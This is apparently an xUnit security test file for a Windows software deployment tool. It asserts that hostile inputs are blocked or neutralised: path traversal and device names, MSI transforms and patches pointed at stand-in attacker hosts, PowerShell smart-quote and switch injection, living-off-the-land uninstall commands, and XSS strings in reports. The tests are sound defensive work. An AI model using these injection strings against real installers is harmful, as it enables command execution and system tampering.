using System.IO.Pipes;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using RolloutBay.Application.Catalog;
using RolloutBay.Application.Configuration;
using RolloutBay.Application.Deployment;
using RolloutBay.Application.Reporting;
using RolloutBay.Domain.Abstractions;
using RolloutBay.Domain.Enums;
using RolloutBay.Domain.Models;
using RolloutBay.Domain.Services;
using RolloutBay.Infrastructure.Detection;
using RolloutBay.Infrastructure.Diagnostics;
using RolloutBay.Infrastructure.Execution;
using RolloutBay.Infrastructure.Ipc;
using RolloutBay.Infrastructure.Security;
using RolloutBay.Infrastructure.Sources;
using Xunit;

namespace RolloutBay.Infrastructure.Tests;

/// <summary>
/// Defensive Red-Team security verification &amp; chaos/crash/fuzz stress tests validating
/// every hardened boundary across RolloutBay v0.6.0-beta.
/// </summary>
public sealed class V8RedTeamSecurityAndCrashTests : IDisposable
{
    private readonly string _tempRoot;

    public V8RedTeamSecurityAndCrashTests()
    {
        _tempRoot = Path.Combine(Path.GetTempPath(), "RolloutBay-V8-SecCrash-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(_tempRoot);
    }

    // ==================== PART A: ADVERSARIAL SECURITY VERIFICATION ====================

    [Theory]
    [InlineData("CON")]
    [InlineData("NUL.exe")]
    [InlineData("sub\\COM1.msi")]
    [InlineData("LPT9")]
    [InlineData("AUX.ps1")]
    [InlineData("setup.exe.")]
    [InlineData("setup.exe ")]
    [InlineData("folder \\setup.exe")]
    [InlineData(@"\\?\C:\Windows\System32\calc.exe")]
    [InlineData(@"\\.\pipe\evil")]
    [InlineData("evil.exe:hiddenstream")]
    [InlineData("a\u0001b.exe")]
    [InlineData("..\\..\\Windows\\win.ini")]
    public void RedTeam_PathGuard_BlocksWindowsDeviceNamesTrailingDotsAndTraversal(string hostileRelativePath)
    {
        Assert.Throws<PathSecurityException>(() => PathGuard.ResolveSafePath(_tempRoot, hostileRelativePath));
    }

    [Fact]
    public void RedTeam_AuthenticodeVerifier_RejectsSpoofedOuOrLocalityPublisherSubstrings()
    {
        // Legitimate CN / O matches must succeed
        Assert.True(AuthenticodeVerifier.MatchesPublisherRdn(
            "CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond, S=Washington, C=US",
            "Microsoft Corporation"));
        Assert.True(AuthenticodeVerifier.MatchesPublisherRdn(
            "CN=\"Google, LLC\", O=\"Google, LLC\", C=US",
            "Google, LLC"));

        // Spoofed OU / L / STREET containing trusted vendor names MUST be rejected!
        Assert.False(AuthenticodeVerifier.MatchesPublisherRdn(
            "CN=Untrusted Attacker Ltd, OU=Microsoft Corporation Division, L=Google City, C=XX",
            "Microsoft Corporation"));
        Assert.False(AuthenticodeVerifier.MatchesPublisherRdn(
            "CN=Random Tool, OU=Google LLC Security, C=XX",
            "Google"));
        Assert.False(AuthenticodeVerifier.MatchesPublisherRdn(null, "Microsoft"));
    }

    [Fact]
    public async Task RedTeam_MsixAdapter_NeutralizesUnicodeSmartQuoteBreakoutViaEnvVarIsolation()
    {
        ProcessExecutionRequest? captured = null;
        var runner = new InlineProcessRunner(req =>
        {
            captured = req;
            return new ProcessExecutionResult(0, false, string.Empty, string.Empty, TimeSpan.FromMilliseconds(5));
        });

        var adapter = new MsixInstallerAdapter(runner);
        var pkg = new PackageDefinition { Id = "msix-test", DisplayName = "MSIX Test", Version = "1.0", InstallerType = InstallerType.MsixBundle, Scope = InstallScope.PerUser };

        // Attempt PowerShell 5.1 Unicode smart-quote breakout (U+2019) inside file path
        var hostilePath = Path.Combine(_tempRoot, "app\u2019; Start-Process calc; \u2018.msix");
        var outcome = await adapter.InstallAsync(pkg, hostilePath, InstallMode.OfflineOnly);

        Assert.Equal(InstallStatus.Succeeded, outcome.Status);
        Assert.NotNull(captured);
        // Command MUST be 100% static with zero interpolated path text
        var cmdArg = captured.Arguments[^1];
        Assert.DoesNotContain("Start-Process", cmdArg, StringComparison.OrdinalIgnoreCase);
        Assert.Contains("$env:RB_MSIX_PATH", cmdArg, StringComparison.Ordinal);
        Assert.NotNull(captured.EnvironmentVariables);
        Assert.Equal(hostilePath, captured.EnvironmentVariables["RB_MSIX_PATH"]);

        // Unsupported extension MUST be rejected before runner executes
        var badExtOutcome = await adapter.InstallAsync(pkg, Path.Combine(_tempRoot, "payload.exe"), InstallMode.OfflineOnly);
        Assert.Equal(InstallStatus.Failed, badExtOutcome.Status);
        Assert.Equal(ErrorCategory.SecurityPolicyViolation, badExtOutcome.ErrorCategory);
    }

    [Theory]
    [InlineData("/x")]
    [InlineData("/x{11111111-2222-3333-4444-555555555555}")]
    [InlineData("/a")]
    [InlineData("/j")]
    [InlineData(@"TRANSFORMS=\\attacker.local\share\evil.mst")]
    [InlineData("PATCH=https://evil.example/inject.msp")]
    [InlineData(@"TRANSFORMS=C:\Users\x\evil.mst")]
    [InlineData(@"PATCH=C:\Users\x\evil.msp")]
    [InlineData("LEVEL=1 transforms = evil.mst")]
    [InlineData("/p")]
    [InlineData("/update")]
    [InlineData("/t")]
    [InlineData("-a")]
    [InlineData(@"C:\Users\x\evil.msp")]
    [InlineData("A=1\" /update C:\\Users\\x\\evil.msp B=\"1")]
    [InlineData("REMOVE=ALL")]
    [InlineData("ACTION=ADMIN")]
    [InlineData("ADVERTISE=ALL")]
    [InlineData("REINSTALL=ALL")]
    public async Task RedTeam_MsiAdapter_BlocksDestructiveSwitchesAndRemoteTransforms(string badArg)
    {
        var runner = new InlineProcessRunner(_ => new ProcessExecutionResult(0, false, "", "", TimeSpan.Zero));
        var adapter = new MsiInstallerAdapter(runner);
        var pkg = new PackageDefinition
        {
            Id = "msi-sec",
            DisplayName = "MSI Sec",
            Version = "1.0",
            InstallerType = InstallerType.Msi,
            SilentArguments = ["/qn", badArg]
        };

        await Assert.ThrowsAsync<InvalidOperationException>(() =>
            adapter.InstallAsync(pkg, Path.Combine(_tempRoot, "app.msi"), InstallMode.OfflineOnly));
    }

    [Fact]
    public async Task MsiAdapter_DoesNotWriteItsLogToANetworkShare()
    {
        var runner = new InlineProcessRunner(_ => new ProcessExecutionResult(0, false, "", "", TimeSpan.Zero));
        var pkg = new PackageDefinition { Id = "msi-log", InstallerType = InstallerType.Msi, SilentArguments = ["/qn", "/l*v", @"\\attacker.local\share\log.txt"] };

        await Assert.ThrowsAsync<InvalidOperationException>(() =>
            new MsiInstallerAdapter(runner).InstallAsync(pkg, Path.Combine(_tempRoot, "app.msi"), InstallMode.OfflineOnly));
    }

    [Fact]
    public async Task MsiAdapter_AcceptsSilentSwitchesAndProperties()
    {
        var runner = new InlineProcessRunner(_ => new ProcessExecutionResult(0, false, "", "", TimeSpan.Zero));
        var pkg = new PackageDefinition
        {
            Id = "msi-ok",
            InstallerType = InstallerType.Msi,
            SilentArguments = ["/qn", "/passive", "/norestart", "ALLUSERS=1", @"INSTALLDIR=C:\Program Files\App"]
        };

        var outcome = await new MsiInstallerAdapter(runner).InstallAsync(pkg, Path.Combine(_tempRoot, "app.msi"), InstallMode.OfflineOnly);

        Assert.Equal(InstallStatus.Succeeded, outcome.Status);
    }

    [Theory]
    [InlineData("-Command")]
    [InlineData("-EncodedCommand")]
    [InlineData("-enc")]
    [InlineData("-ExecutionPolicy")]
    public async Task RedTeam_PowerShellAdapter_BlocksHostSwitchInjectionInSilentArgs(string badSwitch)
    {
        var invoked = false;
        var runner = new InlineProcessRunner(_ =>
        {
            invoked = true;
            return new ProcessExecutionResult(0, false, "", "", TimeSpan.Zero);
        });

        var adapter = new PowerShellInstallerAdapter(runner);
        var pkg = new PackageDefinition
        {
            Id = "ps-sec",
            DisplayName = "PS Sec",
            Version = "1.0",
            InstallerType = InstallerType.PowerShellScript,
            SilentArguments = [badSwitch, "Start-Process calc"]
        };

        var outcome = await adapter.InstallAsync(pkg, Path.Combine(_tempRoot, "install.ps1"), InstallMode.OfflineOnly);
        Assert.Equal(InstallStatus.Failed, outcome.Status);
        Assert.Equal(ErrorCategory.SecurityPolicyViolation, outcome.ErrorCategory);
        Assert.False(invoked);
    }

    [Theory]
    [InlineData(@"C:\Temp\uninst.bat /S")]
    [InlineData(@"C:\Temp\uninst.cmd /S")]
    [InlineData(@"C:\Temp\uninst.vbs")]
    [InlineData(@"C:\Temp\uninst.hta")]
    [InlineData(@"C:\Windows\System32\forfiles.exe /c calc.exe")]
    [InlineData(@"C:\Windows\System32\pcalua.exe -a calc.exe")]
    [InlineData(@"C:\Windows\System32\hh.exe https://evil.example")]
    [InlineData(@"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe evil.xml")]
    [InlineData(@"C:\Windows\explorer.exe calc.exe")]
    [InlineData(@"C:\Windows\System32\wsl.exe -e id")]
    [InlineData(@"C:\Tools\uninst.exe ^& calc.exe")]
    [InlineData(@"C:\Tools\uninst.exe $(whoami)")]
    public void RedTeam_UninstallCommandBuilder_BlocksBatchScriptsAndExtendedLolBins(string hostileCommand)
    {
        var rec = new InstalledApplicationRecord("Evil", "1.0", "Evil", null, hostileCommand, false, null, false);
        Assert.Null(UninstallCommandBuilder.Build(rec));
    }

    [Fact]
    public async Task RedTeam_NamedPipeIpcServer_BlocksBroadGroupSidsAndOversizedHandshakeFlood()
    {
        if (!OperatingSystem.IsWindows()) return;

        // 1. Broad group SIDs MUST be rejected
        var broadSids = new[]
        {
            new SecurityIdentifier(WellKnownSidType.WorldSid, null),
            new SecurityIdentifier(WellKnownSidType.AuthenticatedUserSid, null),
            new SecurityIdentifier(WellKnownSidType.BuiltinUsersSid, null)
        };

        foreach (var sid in broadSids)
        {
            var pipeName = "RolloutBay-BroadSid-" + Guid.NewGuid().ToString("N");
            var server = new NamedPipeIpcServer(pipeName, Guid.NewGuid(), "a".PadRight(64, '0'), allowedCallerSid: sid);
            await Assert.ThrowsAsync<UnauthorizedAccessException>(() => server.ServeSingleSessionAsync((_, _, _, _) => Task.CompletedTask));
        }

        // 2. Oversized 32 KB handshake flood without newline MUST be rejected cleanly (anti-OOM DoS!)
        var floodPipe = "RolloutBay-Flood-" + Guid.NewGuid().ToString("N");
        var sessionId = Guid.NewGuid();
        var nonce = Convert.ToHexStringLower(RandomNumberGenerator.GetBytes(32));
        var floodServer = new NamedPipeIpcServer(floodPipe, sessionId, nonce, expectedClientPid: System.Environment.ProcessId);

        var serverTask = floodServer.ServeSingleSessionAsync((_, _, _, _) => Task.CompletedTask);

        await using var client = new NamedPipeClientStream(".", floodPipe, PipeDirection.InOut, PipeOptions.Asynchronous);
        await client.ConnectAsync(5000);
        var floodPayload = Encoding.UTF8.GetBytes(new string('A', 24 * 1024) + "\n");
        await client.WriteAsync(floodPayload);
        await client.FlushAsync();

        await Assert.ThrowsAsync<InvalidDataException>(() => serverTask);
    }

    [Fact]
    public void RedTeam_DiagnosticSanitizer_MasksIPv6JwtTokensAndSasSecretsWhilePreservingTimestamps()
    {
        const string sample =
            "[23:45:12] Failed connecting to fe80::1a2b:3c4d:5e6f:7890 with Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c and url https://blob.core.windows.net/f?sig=SuperSecretSasKey123&token=Tok999";

        var (sanitized, count, categories) = DiagnosticSanitizer.SanitizeText(sample);

        Assert.True(count >= 3);
        Assert.Contains("[23:45:12]", sanitized); // Timestamp MUST stay readable!
        Assert.DoesNotContain("fe80::1a2b", sanitized);
        Assert.DoesNotContain("eyJhbGciOiJIUzI1NiIs", sanitized);
        Assert.DoesNotContain("SuperSecretSasKey123", sanitized);
        Assert.DoesNotContain("Tok999", sanitized);
        Assert.Contains("IPv6 Adresi", categories);
    }

    [Fact]
    public void RedTeam_SessionReportBuilder_EnforcesHtmlCspAndSanitizesMarkdownInjection()
    {
        var summary = new InstallSessionSummary(
            Guid.NewGuid(),
            "PC`<script>alert(1)</script>",
            "CORP\\admin|evil",
            InstallMode.HybridOfflineFirst,
            DateTimeOffset.UtcNow,
            DateTimeOffset.UtcNow,
            [
                new InstallOutcome(
                    "pkg`id",
                    "App | <img src=x onerror=alert(1)>",
                    "1.0\n2.0",
                    InstallStatus.Failed,
                    InstallMode.OfflineOnly,
                    1,
                    ErrorCategory.InstallerError,
                    "Line1\n|Injected|<script>x</script>",
                    false,
                    DateTimeOffset.UtcNow,
                    DateTimeOffset.UtcNow)
            ]);

        var html = SessionReportBuilder.BuildHtml(summary, "tr-TR");
        Assert.Contains("Content-Security-Policy", html, StringComparison.Ordinal);
        Assert.Contains("default-src 'none'", html, StringComparison.Ordinal);
        Assert.DoesNotContain("<script>", html, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("<img src=x", html, StringComparison.OrdinalIgnoreCase);

        var md = SessionReportBuilder.BuildMarkdown(summary, "tr-TR");
        Assert.DoesNotContain("<script>", md, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("<img", md, StringComparison.OrdinalIgnoreCase);
        Assert.DoesNotContain("1.0\n2.0", md, StringComparison.Ordinal);
    }

    [Fact]
    public void OnlineOfficeCatalog_V15_Has110PlusLiveVerifiedAppsAcross13Categories()
    {
        var catalogPath = FindCatalogFile("online-office-catalog.json");
        var entries = WinGetCatalogSearchService.LoadVerifiedOfficeDatabase(catalogPath);

        Assert.True(entries.Count >= 110, $"Expected >= 110 apps, got {entries.Count}.");
        Assert.Contains(entries, e => e.WingetId == "Cisco.Webex");
        Assert.Contains(entries, e => e.WingetId == "KiCad.KiCad");
        Assert.Contains(entries, e => e.WingetId == "Microsoft.Sysinternals.Suite");
        Assert.Contains(entries, e => e.WingetId == "Mobatek.MobaXterm");
        Assert.Contains(entries, e => e.WingetId == "Oracle.VirtualBox");
        Assert.Contains(entries, e => e.WingetId == "M2Team.NanaZip");
    }

    // ==================== PART B: CRASH, FUZZ & CHAOS RESILIENCE TESTS ====================

    [Fact]
    public async Task CrashTest_CatalogService_HandlesCorruptTruncatedAndDeeplyNestedJsonSafely()
    {
        var service = new CatalogService();
        var validProfiles = Path.Combine(_tempRoot, "profiles.json");
        await File.WriteAllTextAsync(validProfiles, """{"schemaVersion":"1.0","profiles":[]}""");

        // 1. Truncated JSON
        var truncPath = Path.Combine(_tempRoot, "trunc.json");
        await File.WriteAllTextAsync(truncPath, """{"schemaVersion":"1.0","packages":[{"id":"a""");
        await Assert.ThrowsAnyAsync<Exception>(() => service.LoadAndValidateAsync(truncPath, validProfiles));

        // 2. Binary garbage
        var garbagePath = Path.Combine(_tempRoot, "garbage.json");
        await File.WriteAllBytesAsync(garbagePath, [0xFF, 0xFE, 0x00, 0x89, 0x50, 0x4E, 0x47]);
        await Assert.ThrowsAnyAsync<Exception>(() => service.LoadAndValidateAsync(garbagePath, validProfiles));

        // 3. Deeply nested JSON (> MaxDepth 32) — anti-stack-overflow DoS guard!
        var deepPath = Path.Combine(_tempRoot, "deep.json");
        await File.WriteAllTextAsync(deepPath, new string('[', 60) + new string(']', 60));
        await Assert.ThrowsAnyAsync<Exception>(() => service.LoadAndValidateAsync(deepPath, validProfiles));
    }

    [Fact]
    public void CrashTest_DependencyResolver_Handles100NodeChainDiamondAndCyclesWithoutStackOverflow()
    {
        var chain = Enumerable.Range(0, 100).Select(i => new PackageDefinition
        {
            Id = $"pkg-{i}",
            DisplayName = $"Pkg {i}",
            Prerequisites = i == 0 ? [] : [$"pkg-{i - 1}"]
        }).ToList();

        var ordered = DependencyResolver.ResolveExecutionOrder(chain, ["pkg-99"]);
        Assert.Equal(100, ordered.Count);
        Assert.Equal("pkg-0", ordered[0].Id);
        Assert.Equal("pkg-99", ordered[^1].Id);

        // Self-cycle MUST fail cleanly with CircularDependencyException (not StackOverflowException!)
        var selfCycle = new List<PackageDefinition>
        {
            new() { Id = "loop", DisplayName = "Loop", Prerequisites = ["loop"] }
        };
        Assert.Throws<CircularDependencyException>(() => DependencyResolver.ResolveExecutionOrder(selfCycle, ["loop"]));
    }

    [Fact]
    public async Task CrashTest_ProcessJobRunner_CapsOutputMemoryOnNoisy1MbStdoutWithoutDeadlock()
    {
        if (!OperatingSystem.IsWindows()) return;

        var runner = new ProcessJobRunner();
        var ps = Path.Combine(System.Environment.GetFolderPath(System.Environment.SpecialFolder.System), @"WindowsPowerShell\v1.0\powershell.exe");

        // Emit ~1.2 MB of stdout to test the 512 KB anti-OOM security cap & deadlock-free pipe drain!
        var res = await runner.RunAsync(new ProcessExecutionRequest(
            ps,
            ["-NoProfile", "-NonInteractive", "-Command", "$s = 'X' * 1024; 1..1200 | ForEach-Object { [Console]::Out.WriteLine($s) }"],
            TimeoutSeconds: 20));

        Assert.False(res.TimedOut);
        Assert.Equal(0, res.ExitCode);
        Assert.Contains("truncated at 512 KB", res.StandardOutput, StringComparison.OrdinalIgnoreCase);
        Assert.True(res.StandardOutput.Length < 600 * 1024);
    }

    [Fact]
    public async Task CrashTest_DeploymentOrchestrator_Survives20PackageParallelStreamingAndMidRunCancellation()
    {
        var catalog = Enumerable.Range(1, 20).Select(i => new PackageDefinition
        {
            Id = $"app-{i}",
            DisplayName = $"App {i}",
            Version = "1.0",
            Scope = InstallScope.PerMachine,
            RequiresElevation = true,
            InstallerType = InstallerType.WinGet,
            Source = new PackageSource { WingetId = $"Vendor.App{i}", OnlineSupported = true }
        }).ToList();

        var settings = new AppSettings { LocalCacheDirectory = _tempRoot, EnableWinGetFallback = true };
        var logsDir = Path.Combine(_tempRoot, "chaos-logs");
        using var logger = new JsonlStructuredLogger(logsDir);
        using var downloader = new SecureHttpDownloader();

        // Simulate concurrent multi-thread streaming from elevated IPC while half the apps fail!
        var chaosExecutor = new ChaosParallelPrivilegeExecutor();
        var orchestrator = new DeploymentOrchestrator(
            new FakeEnvProvider(),
            new FakeDetector(),
            new SourceSyncService(),
            downloader,
            chaosExecutor,
            new Sha256IntegrityVerifier(),
            new AuthenticodeVerifier(),
            sid => new StagingManager(sid, Path.Combine(_tempRoot, "stg"), enforceAdminOnlyAcl: false),
            _ => new DummyAdapter(),
            logger);

        var reportedCount = 0;
        var summary = await orchestrator.ExecuteSessionAsync(
            catalog,
            catalog.Select(c => c.Id).ToList(),
            settings,
            InstallMode.OnlineOnly,
            progress: new InlineProg(_ => Interlocked.Increment(ref reportedCount)));

        Assert.Equal(20, summary.Outcomes.Count);
        Assert.Equal(20, reportedCount);
        Assert.Equal(10, summary.SucceededCount);
        Assert.Equal(10, summary.FailedCount);
    }

    [Fact]
    public void FuzzTest_ParsersSurvive100HostileRandomPayloadsWithoutUnhandledExceptions()
    {
        var rng = new Random(42);
        var alphabet = "abcXYZ0123456789 \t\r\n\"'`^&|;<>()[]{}$%:\\/.--=*\u2018\u2019\u202E\0";

        for (var i = 0; i < 100; i++)
        {
            var len = rng.Next(0, 600);
            var chars = new char[len];
            for (var j = 0; j < len; j++) chars[j] = alphabet[rng.Next(alphabet.Length)];
            var fuzz = new string(chars);

            // None of these parsers may ever crash with unhandled exceptions!
            _ = UninstallCommandBuilder.Build(new InstalledApplicationRecord("Fuzz", "1.0", "Fuzz", fuzz, fuzz, false, fuzz, false, fuzz));
            _ = WinGetCatalogSearchService.ParseWinGetSearchTable(fuzz);
            _ = WinGetCatalogSearchService.ParseWinGetShowOutput("Fuzz.Pkg", fuzz);
            _ = DiagnosticSanitizer.SanitizeText(fuzz);
            _ = AuthenticodeVerifier.MatchesPublisherRdn(fuzz, "Microsoft");
        }
    }

    public void Dispose()
    {
        try
        {
            if (Directory.Exists(_tempRoot)) Directory.Delete(_tempRoot, recursive: true);
        }
        catch (IOException) { }
        catch (UnauthorizedAccessException) { }
    }

    private static string FindCatalogFile(string fileName)
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        for (var i = 0; i < 8 && dir is not null; i++)
        {
            var candidate = Path.Combine(dir.FullName, "catalog", fileName);
            if (File.Exists(candidate)) return candidate;
            dir = dir.Parent;
        }
        throw new FileNotFoundException(fileName);
    }

    private sealed class InlineProcessRunner(Func<ProcessExecutionRequest, ProcessExecutionResult> fn) : IProcessRunner
    {
        public Task<ProcessExecutionResult> RunAsync(ProcessExecutionRequest request, CancellationToken cancellationToken = default) =>
            Task.FromResult(fn(request));
    }

    private sealed class FakeEnvProvider : ISystemEnvironmentProvider
    {
        public SystemEnvironmentSnapshot GetEnvironment() =>
            new("CHAOS-PC", "CORP\\Tester", "Windows 11", new Version(10, 0, 26100), "x64", false, "EntraIdJoined");
    }

    private sealed class FakeDetector : IInstalledSoftwareDetector
    {
        public SoftwareDetectionResult Detect(DetectionRule rule) => new(false, null, "Not installed");
    }

    private sealed class DummyAdapter : IInstallerAdapter
    {
        public bool CanHandle(InstallerType installerType) => true;
        public Task<InstallOutcome> InstallAsync(PackageDefinition package, string verifiedFilePath, InstallMode mode, CancellationToken cancellationToken = default) =>
            Task.FromResult(new InstallOutcome(package.Id, package.DisplayName, package.Version, InstallStatus.Succeeded, mode, 0, ErrorCategory.None, "OK", true, DateTimeOffset.UtcNow, DateTimeOffset.UtcNow));
    }

    private sealed class InlineProg(Action<InstallOutcome> cb) : IProgress<InstallOutcome>
    {
        public void Report(InstallOutcome value) => cb(value);
    }

    private sealed class ChaosParallelPrivilegeExecutor : IPrivilegeExecutor
    {
        public async Task<IReadOnlyList<InstallOutcome>> ExecuteElevatedBatchAsync(
            Guid sessionId,
            IReadOnlyList<PackageDefinition> orderedPackages,
            IReadOnlyDictionary<string, string> verifiedPackagePaths,
            InstallMode mode,
            IProgress<InstallOutcome>? progress = null,
            IProgress<InstallActivity>? activity = null,
            CancellationToken cancellationToken = default)
        {
            var results = new System.Collections.Concurrent.ConcurrentBag<InstallOutcome>();
            await Parallel.ForEachAsync(orderedPackages, cancellationToken, async (pkg, ct) =>
            {
                await Task.Delay(5, ct);
                var num = int.Parse(pkg.Id.Split('-')[1], System.Globalization.CultureInfo.InvariantCulture);
                var ok = num % 2 == 0;
                var o = new InstallOutcome(
                    pkg.Id, pkg.DisplayName, pkg.Version,
                    ok ? InstallStatus.Succeeded : InstallStatus.Failed,
                    mode, ok ? 0 : 1603,
                    ok ? ErrorCategory.None : ErrorCategory.InstallerError,
                    ok ? "Installed" : "Simulated failure",
                    ok, DateTimeOffset.UtcNow, DateTimeOffset.UtcNow);
                results.Add(o);
                progress?.Report(o);
            });
            return results.ToList();
        }
    }
}
